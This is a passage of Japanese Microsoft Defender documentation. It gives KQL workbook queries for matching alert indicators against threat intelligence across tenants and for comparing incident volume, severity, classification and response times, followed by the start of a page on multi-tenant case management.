    workspace("/subscriptions/<target-sub-id>/resourceGroups/targetTenantRG1/providers/Microsoft.OperationalInsights/workspaces/targetTenantWS1").SecurityAlert;
let SecurityAlert0 =
    workspace("/subscriptions/<home-sub-id>/resourceGroups/homeTenantRG/providers/Microsoft.OperationalInsights/workspaces/homeTenantWS").SecurityAlert;
let SecurityIncident1 =
    workspace("/subscriptions/<target-sub-id>/resourceGroups/targetTenantRG1/providers/Microsoft.OperationalInsights/workspaces/targetTenantWS1").SecurityIncident;
let SecurityIncident0 =
    workspace("/subscriptions/<home-sub-id>/resourceGroups/homeTenantRG/providers/Microsoft.OperationalInsights/workspaces/homeTenantWS").SecurityIncident;
let ThreatIntelObjects =
    workspace("/subscriptions/<home-sub-id>/resourceGroups/homeTenantRG/providers/Microsoft.OperationalInsights/workspaces/homeTenantWS").ThreatIntelObjects;
```

例を使う前に:

- 環境のワークスペースリソースID、テナントID、およびテナント名を入力してください。
- レポート期間用に `StartTime` と `EndTime` 、時間チャート用に `TimeGrain` 、ランク付け結果用に `TopLimitation` 、期間指標用に `BinSize` を定義します。
- 重大度フィルターを定義します。 例では、 `let allSeverities = '*' in~ ('*');` と `'*'` をワークブックパラメータのプレースホルダーとして使用しています。
- インジケーターの例として、アラートエンティティから値を `IOC` 列に抽出します。 脅威インテリジェンス マッチングのために、`MTI` を、`IndicatorId` 列と `TI_Entity` 列を持つアクティブで有効期限切れでないホーム ワークスペース インジケーターとして定義します。

クエリの抜粋にはプレースホルダーと省略されたブランチが含まれています。 それらは単独でコピーしてそのまま実行できるクエリではありません。 実行前に共有定義とコメントで表される分岐を完了してください。 インシデントの抜粋は、1つのテナントブランチを示しています。他のワークスペースの同等ブランチを組み合わせてテナントを比較してください。

#### アクティブ脅威インテリジェンスをロードする

脅威インテリジェンスの例は、ホームワークスペースからのアクティブで期限切れのないインジケーターを使用しています。 この共有定義は、観察可能な値、発生源、信頼度、脅威タイプ、および識別子を保持します:

```kql
// Active threat intelligence from the home workspace
let ActiveTI = materialize(
    workspace("/subscriptions/<home-sub-id>/resourceGroups/homeTenantRG/providers/Microsoft.OperationalInsights/workspaces/homeTenantWS").ThreatIntelIndicators
    | where TimeGenerated > ago(12d)
    | where IsActive and ValidUntil > now()
    | extend ParsedData = parse_json(Data), TI_Entity = tostring(ObservableValue), ConfidenceScore = Confidence
    | extend
        IndicatorType = ParsedData.indicator_types,
        InternalId = tolower(tostring(ParsedData.id)),
        SourceSystem = tostring(ParsedData.name),
        IndicatorId = tostring(ParsedData.id)
);
```

12日間の期間は、あくまで一例のフィルターであり、プラットフォーム要件ではありません。 独自の `MTI`を定義しない例では、以下のマッチ可能な脅威インテリジェンスセットを使用してください:

```kql
let allThreats = '*' in~ ('*');      // replace '*' with a workbook parameter
let allSeverities = '*' in~ ('*');
let MTI = materialize(
    ActiveTI
    | extend ThreatTypes = iff(allThreats, IndicatorType, set_intersect(IndicatorType, dynamic(['*'])))
    | where array_length(ThreatTypes) > 0
    | summarize hint.strategy=shuffle by IndicatorId, TI_Entity
);
```

例4と7は代替的な `MTI` 定義を示しています。 例 6 では、 `InternalId` と `IndicatorId` および `TI_Entity` の両方を保持する必要がありますが、デフォルトのサマリーでは `InternalId`を保持しません。

#### アラートからインジケーターを抽出する

インジケーターの例は、この抽出ブロックをコメントで略したものです。 各アラートブランチにブロックを挿入し、そのブランチのワークスペースマッピングを使用してください。 ブロックは `IOC` 列の観察可能な値ごとに1行を生成します:

```kql
// IOC extraction block (runs inside every tenant branch)
SecurityAlert1
| where TimeGenerated between (StartTime .. EndTime)
| where Entities has '"Type":"ip"'
    or (Entities has '"Type":"dns"' and Entities has "DomainName")
    or Entities has '"Type":"url"'
    or (Entities has '"Type":"mailbox"' and Entities has "MailboxPrimaryAddress")
    or (Entities has '"Type":"filehash"' and Entities has "Value")
| where allSeverities or AlertSeverity in~ ('*')
| extend Entity = parse_json(Entities)
| mv-expand Entity
| extend ParsedEntity = parse_json(Entity)
| extend
    IP = ParsedEntity.Address,
    Domain = tolower(tostring(ParsedEntity.DomainName)),
    Url = tolower(tostring(ParsedEntity.Url)),
    Mailbox = tolower(tostring(ParsedEntity.MailboxPrimaryAddress)),
    FileHash = ParsedEntity.Value
| extend IOC = pack_array(IP, Domain, Url, Mailbox, FileHash)
| mv-expand IOC
| where isnotempty(IOC)
| extend IOC = tostring(IOC)
```

例 1 と 5 では、抽出ブロックの選択期間フィルターの代わりに 30 日ルックバックと日次グループ化が指定されています。 クエリを組み立てる際に、コメントで示された変更を適用してください。

### 共有指標の調査

アラートから観察可能な値を相関させ、複数のテナントに影響を与える活動を特定します。 厳選された脅威インテリジェンスに存在しない共有指標でも調査できます。

1. カスタム ワークブックで比較する調査期間範囲とテナントを選択します。
2. 各ワークスペースの `SecurityAlert` テーブルの `Entities` フィールドから観察可能な値を抽出します。 以下のエンティティタイプと値プロパティを使用してください:

    | エンティティ | エンティティタイプ | 値プロパティ |
    | --- | --- | --- |
    | IP アドレス | `ip` | `Address` |
    | Domain | `dns` | `DomainName` |
    | URL | `url` | `Url` |
    | メールボックス | `mailbox` | `MailboxPrimaryAddress` |
    | ファイル ハッシュ | `filehash` | `Value` |

    ドメイン、URL、メールボックスのアドレスを小文字に変換し、空の値を削除します。
3. 観察可能な値とテナントによる出現数をカウントします。 テナントの結果をまとめ、少なくとも2つの異なるテナントに存在する値を保持します。
4. 共有インジケーターを、影響を受けるテナントと発生数とともにグリッドまたはマトリックスで表示します。 複数の組織にまたがってさらなる調査が必要な指標を優先順位付けしましょう。
5. 共有されたインジケーターを、ホーム ワークスペースの脅威インテリジェンスと比較してください。 脅威の種類、発生源、信頼度、および利用可能な場合は関連する脅威アクターについてマッチを確認します。 一致がない共有インジケーターを、さらなる脅威インテリジェンス分析の候補として検討してください。
6. 各テナントでいつ出現したかを理解するために、指標の活動を時間経過とともに比較してください。 ファーストスポッテッドビューを使用する場合は、クエリのルックバック期間を基準に解釈し、すべての過去データにおけるインジケーターの最初の出現時として解釈してください。
7. 影響を受けたテナントに関するアラートや事案の調査を継続してください。 「 [インシデントとアラートの表示と管理](https://learn.microsoft.com/ja-jp/defender-xdr/mto-incidents-alerts) 」または [「クロステナントの高度なハンティングクエリの実行](https://learn.microsoft.com/ja-jp/defender-xdr/mto-advanced-hunting#run-cross-tenant-queries)」を参照してください。

共有された指標は調査の出発点であり、協調されたキャンペーンの証拠ではありません。 また、インジケーターの発生回数は個別のアラート数ではありません。複数の一致するエンティティを持つアラートは、複数回の発生に寄与することがあります。

#### 例 1: テナント グループのアラートの正常性

各テナントの脅威インテリジェンスに一致したアクティビティを、その最近の基準値と比較します。 クエリは、一致する指標の発生回数を日ごとにカウントし、選択した期間の合計を過去の日平均と比較します。

```kql
let StartTime = startofday(ago(7d));
let EndTime = now();
let Threshold = 10;
let all = materialize(
    union hint.spread=20 isfuzzy=true hint.concurrency=16
    (
        // IOC extraction block over SecurityAlert1, with TimeGenerated > ago(30d)
        // and: | extend Day = startofday(TimeGenerated)
        | summarize hint.strategy=shuffle Alerts = count() by IOC, Day
        | join kind=leftsemi hint.remote=local hint.strategy=shuffle (MTI) on $left.IOC == $right.TI_Entity
        | summarize Counter = sum(Alerts) by Day
        | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
    ),
    ( /* same branch for SecurityAlert0, tagged with the home tenant */ )
    | summarize DailyCount = sum(Counter) by Day, TenantId, TenantName
);
let start = startofday(StartTime);
let end = endofday(EndTime);
let dayAvg = materialize(all | where Day between (start .. end) | summarize DailyCount = sum(DailyCount) by TenantId, TenantName);
let avgAll = materialize(all | where Day < start | summarize AvgMonth = avg(DailyCount) by TenantId);
let halfThreshold = Threshold / 2.0;
avgAll
| join kind=inner dayAvg on TenantId
| extend HighImpactAlerts = iff(DailyCount > AvgMonth * Threshold / 100.0, 0,
                            iff(DailyCount < AvgMonth * halfThreshold / 100.0, 2, 1))
| project TenantName, HighImpactAlerts, BaselineAvg = AvgMonth, TimeRangeAvg = DailyCount
```

テナントごとにテキストステータスと色の両方でタイルまたはハニカムを表示します。 `HighImpactAlerts` は、設定されたしきい値より上が `0`、しきい値の間が `1`、しきい値の半分未満が `2` です。

名前に反して、 `TimeRangeAvg` は日平均ではなく、選択された期間の合計です。 この式は、その合計を日次ベースラインの一定割合と比較します。ベースラインに対する増加率として解釈しないでください。 マッチのない日数は除外され、テナントが表示対象になるには、ベースラインデータと選択期間のマッチの両方が必要です。

#### 例 2: テナント別の主なアラート

このビューを使用して、ホーム ワークスペースの脅威インテリジェンスに一致するアクティビティが最も多いテナントを特定します。

各テナントについてアラートインジケーターを抽出し、インジケーターごとに発生回数をカウントし、 `MTI`に合致するインジケーターを保持します。 結果にテナント情報でタグ付けします。 クエリはその後、ブランチを組み合わせてテナントをランク付けします:

```kql
let TopLimitation = 250;
union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1
    | summarize hint.strategy=shuffle Alerts = count() by IOC
    | top 500000 by Alerts
    | join kind=leftsemi hint.remote=local hint.strategy=shuffle (MTI) on $left.IOC == $right.TI_Entity
    | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
),
( /* same branch for SecurityAlert0 */ )
| summarize Alerts = sum(Alerts) by TenantId, TenantName
| order by Alerts desc
| take TopLimitation
```

テナントごとに結果を棒グラフで表示します。 高いカウントは調査対象のテナントを特定しますが、それは個別のアラートではなく、一致する指標の発生頻度を測定します。 1つのアラートが複数の発生件数として数えられることがあります。

#### 例3:IOCが時間経過で発生するアラート

脅威インテリジェンスと一致した各指標を時間とともに追跡します。 各ブランチは時系列を作成し、`MTI`に一致する指標を保持します。

```kql
let TimeGrain = 2h;
union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1
    | make-series TotalAlerts = count() default=0 on TimeGenerated from StartTime to EndTime step TimeGrain by IOC
    | join kind=leftsemi hint.remote=local hint.strategy=shuffle (MTI) on $left.IOC == $right.TI_Entity
    | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
),
( /* same branch for SecurityAlert0 */ )
```

インジケーターごとに分割され、テナントごとにフィルタされたタイムチャートを表示します。 `TimeGrain`を正の間隔に設定してください。 このクエリはマッチング前に系列を構築するため、join が後に破棄するインジケーターも処理します。

#### 例 4: 上位の IOC

テナント全体でインジケーターを順位付けし、脅威インテリジェンスのソース、脅威タイプ、信頼度、IP国情報を表示します。 この例では、強化された `MTI` 定義を使用しています:

```kql
let MTI = materialize(
    ActiveTI
    | extend ThreatTypes1 = iff(allThreats, IndicatorType, set_intersect(IndicatorType, dynamic(['*'])))
    | where array_length(ThreatTypes1) > 0
    | summarize ThreatTypes = make_set(ThreatTypes1) by IndicatorId, TI_Entity, SourceSystem, ConfidenceScore
);
union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1
    | summarize Alerts = count() by IOC
    | top 500000 by Alerts
    | join kind=inner hint.remote=local hint.strategy=shuffle (MTI) on $left.IOC == $right.TI_Entity
),
( /* same branch for SecurityAlert0 */ )
| summarize Alerts = sum(Alerts) by IOC, SourceSystem, tostring(ThreatTypes), ConfidenceScore
| order by Alerts desc, IOC asc
| take TopLimitation
| extend CountryJson = parse_json(geo_info_from_ip_address(IOC))
| extend CountryCode = iff(isempty(CountryJson), "N/A", CountryJson.country)
| project IOC, Alerts, ThreatTypes, SourceSystem, CountryCode, ConfidenceScore
```

インジケーターとそのインテリジェンスのグリッドを表示します。 この集約は影響を受けたテナントを特定しません。テナントのコンテキストとして例9と組み合わせてください。 異なる情報源は、1つの指標に対して複数の行を生成することがあります。 非IPインジケーターは国欄に `N/A` を返します。

#### 例5: 最初に発見されたIOC

選択した期間に見られたが、30日間のルックバック期間内の選択した期間以外では見られなかった一致した指標を見つけてください。 クエリは報告期間と比較データを分離します:

```kql
let all = materialize(union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1, with TimeGenerated > ago(30d)
    // and: | extend Day = startofday(TimeGenerated)
    | summarize DailyCount = count() by IOC, Day
    | join kind=leftsemi hint.remote=local hint.strategy=shuffle (MTI) on $left.IOC == $right.TI_Entity
    | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
),
( /* same branch for SecurityAlert0 */ ));
let start = startofday(StartTime);
let end = endofday(EndTime);
let rangeOccurence = materialize(all | where Day between (start .. end));
let allResults = materialize(all
    | where Day < start or Day > end
    | join kind=rightanti rangeOccurence on IOC
    | summarize Total = sum(DailyCount) by IOC, TenantId, TenantName);
allResults
| summarize OverallTotal = sum(Total) by IOC
| sort by OverallTotal desc
| take TopLimitation
| join kind=rightsemi allResults on IOC
```

新たに観測されたインジケーターのグリッドや、テナント別に積み重ねられたバーを表示します。 「最初に発見された」とは、比較データには存在しないという意味であり、すべての履歴記録に存在しないわけではありません。 クエリは選択した期間を丸一日単位に拡大します。

#### 例6:主要な脅威アクター

在宅作業スペースの脅威インテリジェンスを活用し、マッチした指標を脅威アクターと関連付けましょう。 この抜粋を使用する前に、コメントで求められているとおり、`InternalId` 内で `MTI` を保持してください:

```kql
let actors = ThreatIntelObjects
    | where StixType == 'threat-actor'
    | extend Data1 = parse_json(Data)
    | extend Actor = tostring(Data1.name), InternalId = tolower(tostring(Data1.id));
let relationships = ThreatIntelObjects
    | where StixType == 'relationship'
    | extend Data1 = parse_json(Data)
    | where (Data1.source_ref startswith_cs "indicator" and Data1.target_ref startswith_cs "threat-actor")
         or (Data1.target_ref startswith_cs "indicator" and Data1.source_ref startswith_cs "threat-actor")
    | extend
        Indicator = tolower(tostring(iff(Data1.source_ref startswith_cs "indicator", Data1.source_ref, Data1.target_ref))),
        ActorId = tolower(tostring(iff(Data1.source_ref startswith_cs "threat-actor", Data1.source_ref, Data1.target_ref)));
let actorsWithIndicators = MTI     // MTI summarized by InternalId, IndicatorId, TI_Entity
    | join kind=inner relationships on $left.InternalId == $right.Indicator
    | join kind=inner actors on $left.ActorId == $right.InternalId
    | project Indicator, ActorId, Actor, TI_Entity;
let allResults = materialize(union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1
    | summarize Alerts = count() by IOC
    | join kind=inner hint.remote=local hint.strategy=shuffle (actorsWithIndicators) on $left.IOC == $right.TI_Entity
    | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
),
( /* same branch for SecurityAlert0 */ )
| summarize Hits = sum(Alerts) by Actor, TenantId, TenantName);
allResults
| summarize TotalHits = sum(Hits) by Actor
| order by TotalHits desc
| take TopLimitation
| join kind=rightsemi allResults on Actor
```

テナントごとにアクターの積み上げ棒グラフを表示します。 両方の脅威インテリジェンステーブルが必要です。 インジケーターとアクター間の複数の関係は、同じヒットを複数回カウントすることがあります。

#### 例7:主要な脅威タイプ

フィッシングやコマンド&コントロールなどの脅威タイプに関連する活動を比較します。 このクエリはインジケータータイプを拡張し、それらの一致した出現件数を順位付けします:

```kql
let MTI = materialize(
    ActiveTI
    | extend ThreatTypes = iff(allThreats, IndicatorType, set_intersect(IndicatorType, dynamic(['*'])))
    | where array_length(ThreatTypes) > 0
    | mv-expand ThreatType = IndicatorType
    | summarize by IndicatorId, TI_Entity, tostring(ThreatType)
);
let allResults = materialize(union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1
    | summarize Alerts = count() by IOC
    | join kind=inner hint.remote=local hint.strategy=shuffle (MTI) on $left.IOC == $right.TI_Entity
    | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
),
( /* same branch for SecurityAlert0 */ )
| summarize Threats = sum(Alerts) by ThreatType, TenantId, TenantName);
allResults
| summarize TotalThreats = sum(Threats) by ThreatType
| order by TotalThreats desc
| take TopLimitation
| join kind=rightsemi allResults on ThreatType
```

テナントフィルター付きの円グラフまたは棒グラフを表示します。 クエリは選択された脅威タイプをフィルタリングしますが、保持する各インジケーターの全タイプを展開します。 あるタイプを通じて選ばれた指標は、他のタイプにも寄与しうる。

#### 例 8: 脅威タイプ一覧

アクティブなホーム ワークスペース インテリジェンスから、ワークブックの脅威タイプ ドロップダウンを設定する:

```kql
ActiveTI
| mv-expand ThreatType = IndicatorType
| distinct tostring(ThreatType)
| take TopLimitation
```

このクエリはホームワークスペースのみを読み取ります。 結果は明示的に並べ替えられておらず、 `TopLimitation`によって制限されます。

#### 例9: IOCによる連携キャンペーン

このビューは、複数の組織に影響を及ぼす活動の早期警告として使用してください。 脅威情報の照合は必要ありません。

クエリは各テナントでのインジケーターの発生回数をカウントし、自己結合を使って異なるテナントで見つかったインジケーターを保持します:

```kusto
let tenantsIOC = materialize(union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1
    | summarize Alerts = count() by IOC
    | top 500000 by Alerts
    | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
),
( /* same branch for SecurityAlert0 */ ));
let repeatIOC = materialize(tenantsIOC
    | join kind=inner tenantsIOC on IOC
    | where TenantId != TenantId1
    | distinct IOC);
let allResults = materialize(tenantsIOC
    | join kind=leftsemi repeatIOC on IOC
    | summarize Total = sum(Alerts) by IOC, TenantId, TenantName);
allResults
| summarize TotalAlerts = sum(Total) by IOC
| order by TotalAlerts desc
| take TopLimitation
| join kind=rightsemi allResults on IOC
```

影響を受けるテナントに対して、グリッドまたはマトリックス内で共有インジケーターを表示します。 それらのテナントに関連するアラートを調査し、その指標を自社で作成した脅威インテリジェンスと比較してください。 インテリジェンスデータセットに含まれていない共有指標は、さらなる分析の対象であり、協調運動の証拠にはなりません。

#### 例 10: 時間の経過に伴う IOC アラート

インジケーターの活動を脅威インテリジェンスのマッチに限定せずに表示できます。 例 3 とは異なり、このクエリは `MTI` を結合しません。

```kql
union hint.spread=20 isfuzzy=true hint.concurrency=16
(
    // IOC extraction block over SecurityAlert1
    | make-series TotalAlerts = count() default=0 on TimeGenerated from StartTime to EndTime step TimeGrain by IOC
    | extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
),
( /* same branch for SecurityAlert0 */ )
```

`TimeGrain`明示的に設定します。 抽出されたすべての指標が含まれているため、結果は大きくなり得ます。 ワークブック内のテナントフィルターや結果制限を使用してビューを制御します。

#### 追加の脅威インテリジェンスビューを選択する

以下のカスタムワークブックビューを使用して、さまざまな調査質問に答えてください:

| ビュー | 調査に関する質問 |
| --- | --- |
| テナント活動と基準値との比較 | どのテナントでマッチングされたインジケーターの活動に変化がありますか? |
| テナント別の一致アクティビティ上位 | どのテナントが最も多くの脅威インテリジェンスマッチを持っていますか? |
| インジケーターの一致の推移 | マッチド活動はいつ増減しましたか? |
| 主要指標 | どの指標が最も多くの一致を持ち、どのようなインテリジェンスがそれを説明しているのでしょうか? |
| 最初に見られたインジケーター | 比較期間中に観察されなかった指標は何でしょうか? |
| 脅威アクターと脅威の種類 | マッチドインジケーターには、どのアクターや脅威カテゴリが関連付けられていますか? |

各クエリがどのように結果を計算しているかを確認してください。 マッチのない日数を除外した基準線は、すべての日を代表しているわけではありません。 複数の関係がその指標をアクターに結びつけている場合、脅威アクターの相関では、その指標が複数回カウントされることがあります。

### テナント間でのインシデント活動を比較する

`SecurityIncident` に対してカスタム ワークブック クエリを使用して、インシデント数、重大度、分類、応答時間を比較します。 これらのビューは指標レベルの調査を補完するものです。

1. 比較のためにテナント、時間範囲、および重大度フィルターを選択します。
2. 各ワークスペース内の各インシデントの最新利用可能なスナップショットを、`IncidentNumber`別にグループ化した`arg_max(TimeGenerated, *)`を使用して保持します。 ワークスペースの結果を結合する前に、元のテナント情報を追加します。
3. 調査上の疑問に答えるインシデントビューを選択してください:

    | ビュー | 比較対象 |
    | --- | --- |
    | インシデントの発生と重大度が高いインシデントの時間経過 | テナントごとの事案数と重大度の変化 |
    | オープンインシデントと期間の分布 | 未解決のインシデントと、オープンのままである期間 |
    | 警報数によるインシデントの順位付け | 最も多くの関連アラートがあるインシデント |
    | 解決時間と解決までの最長時間 | クローズドインシデントの対応時間 |
    | 分類別のクローズ済みインシデント | テナント間の分類パターン |
    | 承認時間 | インシデント作成から最初の修正までの時間 |
    | MITRE ATT&CK戦術別の事案 | インシデントデータに示される戦術 |
4. テナントを比較する前に、報告期間と計算を必ず確認してください。 作成時フィルターは、オープンインシデントビューから古いインシデントを除外します。 解決指標はクローズ済みインシデントを使用します。未解決のインシデントには解決完了までの所要時間はありません。
5. 異常な量、分類、または対応時間の原因となるインシデントを確認します。 影響を受けたテナントで調査を継続し、[Manage cases across multiple tenants](https://learn.microsoft.com/ja-jp/defender-xdr/mto-manage-cases)やインシデントおよびアラートページを使用します。

最初の修正を、検証済み確認イベントではなく、クエリベースの確認措置として扱ってください。 また、1つのインシデントが複数の戦術に寄与することもあり、戦術カウントは個別のインシデントのカウントではありません。

#### 例11:時間経過によるインシデント生成

このビューを使用して、各テナントがいつ何件のインシデントを発生させているかを確認できます。

クエリはインシデントを作成時でフィルタリングし、最新のスナップショットを保持し、重大度フィルターを適用し、インシデント作成を時間間隔ごとにグループ化します。

```kql
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| summarize TotalIncident = count() by bin(CreatedTime, TimeGrain)
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

テナントブランチを結合した後、`TenantName`で分割したタイムチャートを表示します。 同じ報告期間および時間粒度におけるインシデント量の変化を比較し、対応が必要なテナントを特定します。

#### 例12:オープンインシデント

報告期間中に発生したクローズされていないインシデントをカウントします:

```kql
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| where Status != 'Closed'
| count
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

これは完全なバックログカウントではありません。 古いインシデントは、まだオープンの場合でも除外されます。

#### 例13: オープンインシデントの継続時間の分布

インシデントの期間を時間単位のビンにまとめて、長期化したインシデントを抱えるテナントを特定します:

```kql
let BinSize = 1h;
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| extend LastModifiedTime = iff(Status != 'Closed', now(), LastModifiedTime)
| extend OpenTime = LastModifiedTime - CreatedTime
| extend BinTime = round(OpenTime / BinSize)
| summarize AmountPerHour = count() by BinTime
| order by BinTime desc
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

ヒストグラムを表示します。 例名にもかかわらず、クエリにはクローズ済みインシデントが含まれています。未解決のインシデントは現在まで測定され、クローズ済みインシデントは最後の修正まで測定されます。 期間は最も近いビンに四捨五入されます。

#### 例 14: アラート数によるトップインシデント

最も関連したアラートを持つインシデントを特定します。 抜粋はテナント内のインシデントを順位付けし、ワークスペースユニオンの後に追加のグローバル順位を示しています:

```kql
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| extend AlertsCount = parse_json(AdditionalData).alertsCount
| project Title, IncidentName, IncidentNumber, AlertsCount, CreatedTime
| order by tolong(AlertsCount) desc
| take TopLimitation
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
// after the union: | order by tolong(AlertsCount) desc | take TopLimitation
```

テナントブランチを結合した後、コメントで説明されている最終的なソートと制限を適用します。 そのステップがなければ、結果はテナントごとのランキングのままです。

#### 例15: 解決までの平均時間

報告期間中にクローズされたインシデントの平均解決期間を比較する:

```kql
SecurityIncident1
| where ClosedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| where Status == 'Closed'
| extend BinTime = round((ClosedTime - CreatedTime) / BinSize)
| summarize Average = avg(BinTime)
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

このクエリを使用する前に `BinSize` を定義してください。 平均化する前に各持続時間を丸めるため、結果は生の持続時間の平均よりも精度が低い。 報告期間はクローズ時刻に基づいています。

#### 例16:解決にかかる最長時間

各テナント内のインシデントを解決時間(分)で順位付けします:

```kql
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| extend Minutes = round((ClosedTime - CreatedTime) / 1m)
| sort by Minutes desc
| take TopLimitation
| project Title, IncidentName, IncidentNumber, Minutes, CreatedTime
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

報告期間は作成時刻に基づいています。 未解決のインシデントには完了した解決所要時間はありません。 この制限はテナントごとに適用されます。グローバルランキングには、UNION の後に最終的なソートと制限が必要です。

#### 例17: 分類別のクローズ済みインシデント

このビューを使って、真陽性、良性陽性、偽陽性、未確定の分類を比較します。

クエリは報告期間中にクローズされたインシデントを選択し、その分類をカウントします:

```kql
SecurityIncident1
| where ClosedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| where Status == 'Closed'
| summarize count() by Classification
| sort by Classification desc
| take TopLimitation
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

組織間で分類を比較する際はテナント情報を保持してください。 高い誤検知率は、検出の調整が必要なテナントを特定することが可能です。 結合分類ビューの場合は、ワークスペースのユニオン後に `Classification` で集計します。

#### 例18: 承認までの平均時間

例のファーストアクション指標を注意深く確認してください:提供されるクエリは、すでに確認済みであっても、これまで閉じられていないすべてのインシデントを測定します。

```kql
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| extend FirstModifiedTime = iff(Status != 'Closed', now(), FirstModifiedTime)
| extend BinTime = round((FirstModifiedTime - CreatedTime) / BinSize)
| summarize Average = avg(BinTime)
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

実行前に `BinSize` を定義してください。 この結果を厳密な確認時間の測定値として扱わないでください。 その計算には実際の `FirstModifiedTime`が必要で、値が空のときのみ現在の時刻を使用します。

#### 例19:MITRE AT&CK戦術による事案

各テナントの事案で示された戦術を比較してみましょう:

```kql
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where allSeverities or Severity in~ ('*')
| extend Tactics = parse_json(AdditionalData).tactics
| mv-expand Tactic = Tactics
| summarize TacticsCount = count() by tostring(Tactic)
| order by TacticsCount desc
| take TopLimitation
| extend TenantId = "<target-tenant-id>", TenantName = "targetTenantName1"
```

1つのインシデントは、記載された戦術ごとに1回カウントされます。 テナント間の統合ビューを作成するには、ワークスペースのユニオン後にタクティックごとに集計します。

#### 例20: 経時的な重大度の高いインシデント

重大度の高いインシデント発生をテナントおよびレポート間隔ごとに追跡する：

```kql
SecurityIncident1
| where CreatedTime between (StartTime .. EndTime)
| summarize arg_max(TimeGenerated, *) by IncidentNumber
| where Severity == 'High'
| extend TenantId = "<target-tenant-id>"
| make-series TotalIncident = count() default=0 on CreatedTime from StartTime to EndTime step TimeGrain by TenantId
| extend TenantName = "targetTenantName1"
```

テナントごとに、明示的に positive を指定したタイムチャートを表示します `TimeGrain`。 このビューでは、共有の重大度パラメーターを使用せず、高重大度を直接選択します。

### クエリのスコープと制限を解釈する

カスタムクロスワークスペース結果は、選択したワークスペース、委任されたアクセス、フィルター、利用可能なレコードによって異なります。 次の考慮事項に注意してください。

- マッチ可能な脅威インテリジェンスセットなど、複数回参照されるクエリ結果には `materialize()` を使用します。
- `isfuzzy=true` は union source resolution に適用され、すべての実行失敗に適用されるわけではありません。 クロスワークスペースクエリでは、ワークスペースが欠落するとクエリが失敗します。 結果が完全に網羅されていると見なす前に、クエリ警告を確認してください。 [ユニオンオペレーター](https://learn.microsoft.com/ja-jp/kusto/query/union-operator)を参照。
- テナントあたりの結果制限を適用して、大規模な中間結果セットを制御します。 その制限は比較から指標や事案を省略することがあります。
- クロスワークスペース クエリの制限で必要な場合は、大規模なテナント集団をグループに分割します。
- ホーム ワークスペースの脅威インテリジェンスとターゲット ワークスペースのアラートは区別してください。 インテリジェンスは指標を記述します。アラートは、調査するテナント内でそれらの発生状況を示します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-manage-cases"} -->
## Microsoft Defenderマルチテナント ポータルで複数のテナント間でケースを表示および管理する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-manage-cases
- Summary: Microsoft Defenderマルチテナント ポータルを使用して、複数のテナント間でケースを管理する方法について説明します。

[**Microsoft Defenderマルチテナントポータル**](https://mto.security.microsoft.com)のケース管理は、複数のテナントからのセキュリティオペレーション(SecOps)ケースを一つのビューで閲覧・管理することを可能にします。 ケースマネジメントは、インシデントケースやジェネリックケースを含む複数のケースタイプをサポートしています。

Note

インシデント ケースは現在プレビュー提供中であり、Microsoft Defender マルチテナント管理で複数のテナントにまたがるインシデントを管理するための推奨される方法です。 レガシーインシデント体験はプレビュー中も引き続き利用可能です。 レガシー体験については、「[Microsoft Defender マルチテナント管理におけるインシデントとアラートの表示および管理](https://learn.microsoft.com/ja-jp/defender-xdr/mto-incidents-alerts)」をご覧ください。

マルチテナント案件の経験を活用して:

- 複数のテナントにまたがるケースの閲覧と管理
- 複数の入居者からのインシデント案件のトリアージと優先順位付け
- 一般的なケースのカスタムステータス値で独自のケースワークフローを定義しましょう
- コラボレーターにタスクを割り当て、期限を構成する
- RBAC を使用してケースへのアクセスを管理する
- テナント専用のMicrosoft Defenderポータルでケースを開き、より深い調査や対応を受けましょう

